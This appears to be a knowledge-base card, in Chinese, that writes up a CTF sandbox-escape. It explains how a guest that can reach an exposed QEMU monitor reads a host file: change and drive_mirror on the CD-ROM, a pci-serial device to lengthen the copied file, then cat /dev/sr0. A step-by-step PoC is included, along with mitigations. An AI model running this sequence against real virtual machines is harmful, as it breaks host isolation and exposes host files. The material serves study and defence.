---
id: binary-pwn-sandbox-escape-qemu-monitor-block-change-chardev-serial-host-file-read
title: QEMU monitor 可用但 migrate 被禁时读宿主文件：change 把宿主文件挂成 CD-ROM、drive_mirror 复制、chardev-add tty + pci-serial 追加内容凑长度后 cat /dev/sr0
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-monitor-block-change-chardev-serial-host-file-read
tags:
- qemu
- monitor
- sandbox-escape
- virtualization
- block-device
- chardev
- serial
- host-file-read
- misconfiguration
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1449
  verified_at: '2026-12-21T02:14:26+08:00'
  notes: 已对照原文 PWN 第三题文字与 exp 核对：monitor 未重定向→pwntools 发 x01c 进出 monitor；migrate 被去掉；info block 见 ide1-cd0 为 cdrom（/dev/sr0），change ide1-cd0 flag 后 cat /dev/sr0 无报错但无输出、需文件足够长；drive_mirror 复制、chardev-add serial 后端 + device_add pci-serial、guest 向 /dev/ttyS4 循环 echo 500 次加长、device_del/chardev-remove/block_job_cancel 收尾、change 换回后 cat /dev/sr0 读出，均与原文 exp 一致（卡内用 copy 占位）；原文未给 QEMU 版本；dedup 复核：binary-pwn-sandbox-escape-qemu-monitor-stdio-ctrl-a-c-host-access（0.919 related）仅覆盖 Ctrl-A c 入口与 pmemsave/migrate 等通用能力且其原文未记录具体命令，本卡是 migrate 被删后用块设备+串口后端读宿主文件的完整链，--force 与 dedup_review 成立；另一 related 为 VGA OOB 设备逃逸，机制不同；未本地复现。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-qemu-monitor-block-change-chardev-serial-host-file-read/
draft: false
kb_aliases:
- QEMU monitor change ide1-cd0
- drive_mirror 复制 宿主文件
- chardev-add tty pci-serial 追加
- /dev/sr0 读 flag
- QEMU monitor 块设备 读宿主文件
- monitor 无 migrate 逃逸
---

## 一句话结论

QEMU 的 monitor 没有被隔离（guest 内 `Ctrl-A c` 可进入），但 `migrate` 等直接执行命令被移除时，仍可用 monitor 的块设备/字符设备命令读取宿主文件：`change ide1-cd0 <文件>` 把宿主文件作为 CD 镜像插入（guest 侧 `/dev/sr0`），`drive_mirror ide1-cd0 <新文件>` 复制一份，`chardev-add serial,path=<新文件>` + `device_add pci-serial` 后从 guest 向新出现的串口 `/dev/ttyS4` 反复 echo 追加内容让文件足够长，再 `change ide1-cd0 <新文件>` 挂回并 `cat /dev/sr0` 读出内容。

## 原理

- **monitor 是宿主侧管理接口**：QEMU 以 `-nographic` 或串口接 stdio 且未 `-monitor null` 时，monitor 暴露给 guest 终端，`Ctrl-A` 后按 `C` 即可切入 `(qemu)` 提示符（见关联卡）。本题 monitor 里没有重定向，说明可进入；`migrate` 命令被去掉，但 `change`、`drive_mirror`、`chardev-add`、`device_add` 等仍在。
- **CD-ROM 挂宿主文件**：`info block` 可见 `ide1-cd0` 是 CD-ROM，guest 侧对应 `/dev/sr0`；未插盘（no medium）时 `cat /dev/sr0` 报错。用 `change ide1-cd0 <相对路径>` 可以把宿主当前目录下的文件当作 CD 镜像插入，guest 里 `/dev/sr0` 就有内容。
- **为什么要「变长」**：直接 cat 没有输出——原文发现文件太小时读不出内容，需要把镜像文件做「足够长」（block 层按扇区读，小文件读不到数据）。
- **复制与追加**：
  - `drive_mirror ide1-cd0 <name>`：块设备 mirror 作业把 CD 内容复制到新文件 `<name>`；
  - `chardev-add serial,id=s1,path=<name>` 把新文件作为串口后端；`device_add pci-serial,id=ss,chardev=s1` 给 guest 加一块 PCI 串口（对应 `/dev/ttyS4`）；
  - 回到 guest 向 `/dev/ttyS4` 循环 `echo` 追加数据，文件被写长；
  - 再回 monitor：`device_del ss`、`chardev-remove s1`、`block_job_cancel ide1-cd0` 收尾，`change ide1-cd0 <name>` 把加长后的文件换回 CD，guest 里 `cat /dev/sr0` 即读出 flag。
- **本质**：只要有 monitor 就拥有大量宿主侧块设备/字符设备能力，「删掉 migrate」并不能堵住宿主文件读取。

## 触发条件

- QEMU monitor 可达（未 `-monitor null`，串口与 monitor 共用 stdio，guest 终端可用 `Ctrl-A c`）。
- monitor 中存在 cdrom 类块设备（`ide1-cd0` → `/dev/sr0`），且 `change`/`drive_mirror`/`chardev-add`/`device_add` 等 HMP 命令未被删除。
- guest 内可向 `/dev/sr0` 读、向新串口 `/dev/ttyS4` 写（有 shell）。

## 利用步骤

1. 进入 monitor：向串口发送 `Ctrl-A c`（pwntools 中 `Ctrl-A` 即 `\x01`，所以发 `"\x01c"`）；确认出现 `(qemu)`。
2. `info block` 查看块设备，确认 `ide1-cd0` 为 cdrom（guest 内 `/dev/sr0`）。
3. `change ide1-cd0 <flag 文件相对路径>` 插入镜像；guest 里 `cat /dev/sr0` 试试（可能无输出，需要后面的加长）。
4. `drive_mirror ide1-cd0 <copy>` 复制出 `<copy>`；`chardev-add serial,id=s1,path=<copy>`；`device_add pci-serial,id=ss,chardev=s1`。
5. `Ctrl-A c` 回 guest，向串口节点追加内容：`for i in $(seq 1 500); do echo aaaaaaaaaaaaaaaaaaaa > /dev/ttyS4; done`（使文件足够长）。
6. `Ctrl-A c` 回 monitor：`device_del ss`、`chardev-remove s1`、`block_job_cancel ide1-cd0`；`change ide1-cd0 <copy>`。
7. 回 guest `cat /dev/sr0` 读出 flag。

## PoC

```text
# 进入 monitor
\x01c
(qemu) change ide1-cd0 flag
(qemu) drive_mirror ide1-cd0 copy
(qemu) change ide1-cd0 flag
(qemu) chardev-add serial,id=s1,path=copy
(qemu) device_add pci-serial,id=ss,chardev=s1
# 回到 guest 追加内容
\x01c
for i in `seq 1 500`; do echo aaaaaaaaaaaaaaaaaaaa > /dev/ttyS4; done
# 回到 monitor 收尾并换回加长后的镜像
\x01c
(qemu) device_del ss
(qemu) chardev-remove s1
(qemu) block_job_cancel ide1-cd0
(qemu) change ide1-cd0 copy
# 回 guest 读镜像
\x01c
cat /dev/sr0
```

## 变体与关联

- 入口同源：[[binary-pwn-sandbox-escape-qemu-monitor-stdio-ctrl-a-c-host-access]]（monitor 暴露与 Ctrl-A c 进入；那条用 pmemsave/migrate 等通用宿主能力，本卡是 migrate 被移除后改用块设备 + 串口后端读宿主文件的完整流程，触发环境与利用过程明显不同）。
- 其他 QEMU 逃逸卡：[[binary-pwn-sandbox-escape-qemu-semihosting-svc-host-command]]、[[binary-pwn-sandbox-escape-qemu-tulip-descriptor-length-oob-function-pointer]]。
- 边界：`-monitor null` 或 monitor 不暴露给 guest 时整个面对 guest 关闭；`change` 只能指向 QEMU 进程能读的路径。

## 检测与防御

- 启动 QEMU 时始终 `-monitor null`（或把 monitor 放到不可达的独立通道并鉴权）。
- 精简 HMP 命令集（编译期去除 device_add/chardev-add/change 等），或用 QMP 替代并限制权限。
- 不要把 flag 等敏感文件放在 QEMU 进程可读的同目录；限制 QEMU 进程文件系统权限（沙箱、chroot）。
